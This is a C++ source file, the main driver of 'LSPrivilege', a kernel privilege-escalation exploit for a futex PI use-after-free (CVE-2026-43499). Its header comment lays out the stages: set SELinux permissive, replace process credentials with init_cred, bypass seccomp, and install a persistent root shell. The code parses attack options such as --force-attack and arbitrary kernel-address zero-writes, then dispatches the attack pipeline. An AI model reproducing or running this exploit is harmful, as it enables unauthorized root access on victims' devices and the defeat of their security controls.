/*
 * LSPrivilege — CVE-2026-43499 futex PI UAF exploit
 *
 * W1: SELinux permissive -> W2: cred = init_cred -> W3: seccomp bypass ->
 * independent root shell: ksud late-load + module watch.
 *
 * This translation unit is the thin adapter: parse, run the stage sequence and
 * map the outcome to the process exit code. Setup, attack primitives, victim
 * protocol and stage policy live in their own units under lsprivilege::attack,
 * lsprivilege::session::victim, lsprivilege::race and lsprivilege::session::stages.
 */

#include "common.h"

#include "profile/entry.h"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"
#include "route/orchestrator.hpp"

#include <array>
#include <memory>
#include <string>
#include <string_view>

using namespace lsprivilege;


int main(int argc, char **argv) {
    try {
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        binary_profile::component_ids ids{
            static_cast<uint16_t>(runtime::FrontendKind::RootChild),
            static_cast<uint16_t>(runtime::BackendKind::Cve2026_43499),
            0,
        };

        bool app_call = false;
        bool force_attack = false;
        bool status_record = false;
        const char *prebuilt_path = nullptr;
        const char *dump_dir = nullptr;
        config::RunMode run_mode = config::RunMode::Full;
        uint64_t zero_addr = 0;
        bool zero_leaf = true;
        for (int32_t i = 1; i < argc; i++) {
            if (std::string_view(argv[i]) == "--lsprivilege-app-call") {
                app_call = true;
            } else if (std::string_view(argv[i]) == "--force-attack") {
                force_attack = true;
            } else if (std::string_view(argv[i]) == "--enable-status-record") {
                status_record = true;
            } else if (std::string_view(argv[i]) == "--load-prebuilt-profile" &&i + 1 < argc) {
                prebuilt_path = argv[++i];
            } else if (std::string_view(argv[i]) == "--dump-kernel-log" && i + 1 < argc) {
                dump_dir = argv[++i];
            } else if (std::string_view(argv[i]) == "--w1-only") {
                run_mode = config::RunMode::W1Only;
            } else if (std::string_view(argv[i]) == "--zero-only" && i + 1 < argc) {
                const char *arg = argv[++i];
                errno = 0;
                char *end = nullptr;
                const unsigned long long parsed = strtoull(arg, &end, 16);
                if (errno != 0 || parsed == 0 || !end || *end != '\0') {
                    pr_error("invalid --zero-only image address: %s\n", arg);
                    return 1;
                }
                run_mode = config::RunMode::ZeroOnly;
                zero_addr = static_cast<uint64_t>(parsed);
            } else if (std::string_view(argv[i]) == "--zero-leaf" && i + 1 < argc) {
                const char *arg = argv[++i];
                if (arg[0] == '0' && arg[1] == '\0') zero_leaf = false;
                else if (arg[0] == '1' && arg[1] == '\0') zero_leaf = true;
                else {
                    pr_error("invalid --zero-leaf value: %s (use 0 or 1)\n", arg);
                    return 1;
                }
            } else {
                pr_error("usage: %s [--lsprivilege-app-call | --load-prebuilt-profile <bin>]"
                " [--dump-kernel-log <dir>] [--force-attack] [--enable-status-record]"
                " [--w1-only | --zero-only <nominal_hex_addr> [--zero-leaf 0|1]]\n", argv[0]);
                return 1;
            }
        }
        if (app_call && prebuilt_path) {
            pr_error("choose one entrypoint\n");
            return 1;
        }
        {
            auto &runtime = config::runtime_config_snapshot();
            runtime.run_mode = run_mode;
            runtime.zero_write.enabled = run_mode == config::RunMode::ZeroOnly;
            runtime.zero_write.image_addr = zero_addr;
            runtime.zero_write.leaf = zero_leaf;
        }
        if (status_record && !app_call) {
            pr_error("--enable-status-record requires --lsprivilege-app-call\n");
            return 1;
        }
        support::run_state::configure(status_record);

        int32_t loaded;
        if (prebuilt_path != nullptr) {
            loaded = profile_entry::read_priv1_file(prebuilt_path, &decoded, release_buf.data(), release_buf.size(), &ids);
        } else if (app_call) {
            loaded = status_record
                         ? profile_entry::read_priv1_frame_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids)
                         : profile_entry::read_priv1_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids);
        } else {
            pr_error("no entrypoint: pass --lsprivilege-app-call or --load-prebuilt-profile <bin>\n");
            return 1;
        }
        if (loaded != 0) {
            pr_error("cannot load profile\n");
            throw FatalError{};
        }

        auto &session = session::g_exploit_session;
        /* The component selection comes from the wire; the route field is the
         * fallback when a middleware id was not carried. */
        if (ids.middleware == 0) {
            ids.middleware = static_cast<uint16_t>(decoded.route_kind());
        }
        const runtime::ComponentSelection selection{
            static_cast<runtime::FrontendKind>(ids.frontend),
            static_cast<runtime::BackendKind>(ids.backend),
            static_cast<runtime::MiddlewareKind>(ids.middleware),
        };
        if (!runtime::selection_supported(selection)) {
            /* Known-but-unavailable ids land here (unknown ids were rejected at
             * decode time), with the three dimensions named for diagnosis. */
            const std::string frontend(runtime::frontend_name(selection.frontend));
            const std::string backend(runtime::backend_name(selection.backend));
            const std::string middleware(runtime::middleware_name(selection.middleware));
            pr_error("unsupported component selection: frontend=%s backend=%s middleware=%s\n",
                     frontend.c_str(), backend.c_str(), middleware.c_str());
            throw FatalError{};
        }
        /* Batch 4 (D1=B): the orchestrator dispatches the catalogued pipeline
         * directly (backend steps + frontend handoff). DiagnosticStop is a
         * successful early stop (objective already met), not a full run. */
        const runtime::RunResult result = runtime::run_orchestrated_pipeline(
            session, selection, decoded, dump_dir, force_attack);
        switch (result.code) {
            case runtime::RunCode::Rejected:
                pr_error("orchestrator rejected the component selection\n");
                throw FatalError{};
            case runtime::RunCode::Failed:
                return 1;
            case runtime::RunCode::Completed:
            case runtime::RunCode::DiagnosticStop:
                return 0;
        }
        throw FatalError{};
    } catch (const FatalError &) {
        return 1;
    }
}
